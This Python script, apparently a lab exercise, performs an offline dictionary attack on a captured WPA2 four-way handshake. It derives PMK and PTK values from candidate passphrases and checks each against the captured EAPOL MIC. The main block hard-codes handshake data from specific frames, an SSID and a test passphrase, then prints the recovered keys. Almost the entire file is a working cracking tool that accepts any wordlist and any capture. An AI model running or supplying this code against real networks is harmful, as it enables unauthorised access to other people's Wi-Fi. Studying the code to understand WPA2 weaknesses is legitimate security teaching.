import hashlib
import hmac
import struct
import time
from typing import List, Optional, Tuple


def pbkdf2_hmac_sha1_manual(
    passphrase: str,
    ssid: str,
    iterations: int = 4096,
    dk_len: int = 32,
) -> bytes:
    """Manual RFC 2898 PBKDF2-HMAC-SHA1 implementation to derive the 256-bit PMK."""
    password = passphrase.encode("utf-8")
    salt = ssid.encode("utf-8")
    hash_len = 20
    derived = bytearray()
    block_num = 1

    while len(derived) < dk_len:
        u = hmac.new(
            password,
            salt + struct.pack(">I", block_num),
            hashlib.sha1,
        ).digest()
        acc = bytearray(u)

        for _ in range(1, iterations):
            u = hmac.new(password, u, hashlib.sha1).digest()
            for i in range(hash_len):
                acc[i] ^= u[i]

        derived.extend(acc)
        block_num += 1

    return bytes(derived[:dk_len])


def prf_512_sha1(key: bytes, label: bytes, data: bytes) -> bytes:
    """IEEE 802.11i PRF-512 using HMAC-SHA1, returning 64 bytes (512 bits)."""
    output = bytearray()
    counter = 0
    while len(output) < 64:
        body = label + b"\x00" + data + bytes([counter])
        digest = hmac.new(key, body, hashlib.sha1).digest()
        output.extend(digest)
        counter += 1
    return bytes(output[:64])


def derive_ptk(
    pmk: bytes,
    ap_mac: bytes,
    sta_mac: bytes,
    anonce: bytes,
    snonce: bytes,
) -> bytes:
    """Derives the 64-byte (512-bit) PTK from PMK, MACs, and nonces."""
    if len(ap_mac) != 6 or len(sta_mac) != 6:
        raise ValueError("AP_MAC and STA_MAC must each be 6 bytes.")
    if len(anonce) != 32 or len(snonce) != 32:
        raise ValueError("ANONCE and SNONCE must each be 32 bytes.")

    min_mac, max_mac = (ap_mac, sta_mac) if ap_mac < sta_mac else (sta_mac, ap_mac)
    min_nonce, max_nonce = (anonce, snonce) if anonce < snonce else (snonce, anonce)

    data = min_mac + max_mac + min_nonce + max_nonce
    return prf_512_sha1(pmk, b"Pairwise key expansion", data)


def zero_eapol_mic(eapol_m2: bytes) -> bytes:
    """Returns a copy of EAPOL Message 2 with the 16-byte Key MIC (offset 81..97) zeroed."""
    if len(eapol_m2) < 97:
        raise ValueError("EAPOL Message 2 frame is shorter than expected.")
    buf = bytearray(eapol_m2)
    buf[81:97] = b"\x00" * 16
    return bytes(buf)


def verify_mic_hmac_sha1(
    kck: bytes,
    eapol_m2_zeroed: bytes,
    captured_mic: bytes,
) -> bool:
    """Verifies the 16-byte EAPOL MIC using HMAC-SHA1-128 under the KCK."""
    if len(captured_mic) != 16:
        raise ValueError("CAPTURED_MIC must be 16 bytes (32 hex chars).")
    computed = hmac.new(kck, eapol_m2_zeroed, hashlib.sha1).digest()[:16]
    return hmac.compare_digest(computed, captured_mic)


def run_candidate_search(
    ssid: str,
    ap_mac: bytes,
    sta_mac: bytes,
    anonce: bytes,
    snonce: bytes,
    eapol_m2_zeroed: bytes,
    captured_mic: bytes,
    candidates: List[str],
) -> Tuple[Optional[str], float, int]:
    """Evaluates candidate passphrases via manual PBKDF2-HMAC-SHA1 and MIC verification."""
    start = time.perf_counter()
    tested = 0

    for candidate in candidates:
        tested += 1
        pmk = pbkdf2_hmac_sha1_manual(candidate, ssid, iterations=4096, dk_len=32)
        ptk = derive_ptk(pmk, ap_mac, sta_mac, anonce, snonce)
        kck = ptk[:16]

        if verify_mic_hmac_sha1(kck, eapol_m2_zeroed, captured_mic):
            elapsed = time.perf_counter() - start
            return candidate, elapsed, tested

    elapsed = time.perf_counter() - start
    return None, elapsed, tested


def benchmark_hashlib_pbkdf2(ssid: str, candidates: List[str]) -> Tuple[float, float]:
    """Benchmarks standard-library hashlib.pbkdf2_hmac('sha1', ...) throughput."""
    salt = ssid.encode("utf-8")
    start = time.perf_counter()
    for candidate in candidates:
        hashlib.pbkdf2_hmac("sha1", candidate.encode("utf-8"), salt, 4096, dklen=32)
    elapsed = time.perf_counter() - start
    rate = len(candidates) / elapsed if elapsed > 0 else 0.0
    return elapsed, rate


if __name__ == "__main__":
    # Test network SSID and passphrase
    SSID = "KEVIN VIGGERS"
    TEST_PASSPHRASE = "Purdue2026!"

    # Frame 311 (Message 1 of 4) and Frame 334 (Message 2 of 4) parameters
    AP_MAC = bytes.fromhex("da792685bf3f")
    STA_MAC = bytes.fromhex("8ec298b0a7bd")
    ANONCE = bytes.fromhex("c29d82262b9cb4cd9d7cd8e30431ae88a6929942b2e6e0f5fa1816b12f7eb3ae")
    SNONCE = bytes.fromhex("c7adcc900adc34f583e3b9f62125d8aac32dc48fff3d3bb77b1db85ad8132cc8")
    CAPTURED_MIC = bytes.fromhex("d2f96208ec24d47ceb32eeaf3e3913a8")

    # 802.1X Authentication payload from Frame 334 (121 bytes)
    EAPOL_M2_RAW = bytes.fromhex(
        "02030075"
        "02"
        "010a"
        "0010"
        "0000000000000001"
        "c7adcc900adc34f583e3b9f62125d8aac32dc48fff3d3bb77b1db85ad8132cc8"
        "00000000000000000000000000000000"
        "0000000000000000"
        "0000000000000000"
        "d2f96208ec24d47ceb32eeaf3e3913a8"
        "0016"
        "30140100000fac040100000fac040100000fac020c00"
    )
    EAPOL_M2_ZEROED = zero_eapol_mic(EAPOL_M2_RAW)

    candidates = [
        "password123",
        "letmein2026",
        "wireless1234",
        TEST_PASSPHRASE,
    ]

    found, manual_elapsed, tested = run_candidate_search(
        ssid=SSID,
        ap_mac=AP_MAC,
        sta_mac=STA_MAC,
        anonce=ANONCE,
        snonce=SNONCE,
        eapol_m2_zeroed=EAPOL_M2_ZEROED,
        captured_mic=CAPTURED_MIC,
        candidates=candidates,
    )

    manual_rate = tested / manual_elapsed if manual_elapsed > 0 else 0.0
    stdlib_elapsed, stdlib_rate = benchmark_hashlib_pbkdf2(SSID, candidates)

    print("=== WPA2 PBKDF2-HMAC-SHA1 Lab Results ===")
    print(f"SSID:             {SSID}")
    print(f"Candidates tried: {tested}")
    print(f"Manual PBKDF2:    {manual_elapsed:.4f}s ({manual_rate:.2f} keys/sec)")
    print(f"hashlib PBKDF2:   {stdlib_elapsed:.4f}s ({stdlib_rate:.2f} keys/sec)")

    if found is not None:
        pmk = pbkdf2_hmac_sha1_manual(found, SSID, iterations=4096, dk_len=32)
        kck = derive_ptk(pmk, AP_MAC, STA_MAC, ANONCE, SNONCE)[:16]
        print(f"[+] MATCH FOUND:  '{found}'")
        print(f"    PMK (256-bit): {pmk.hex()}")
        print(f"    KCK (128-bit): {kck.hex()}")
    else:
        print("[-] No MIC match in candidate list (verify SSID, passphrase, or Message 1/2 fields).")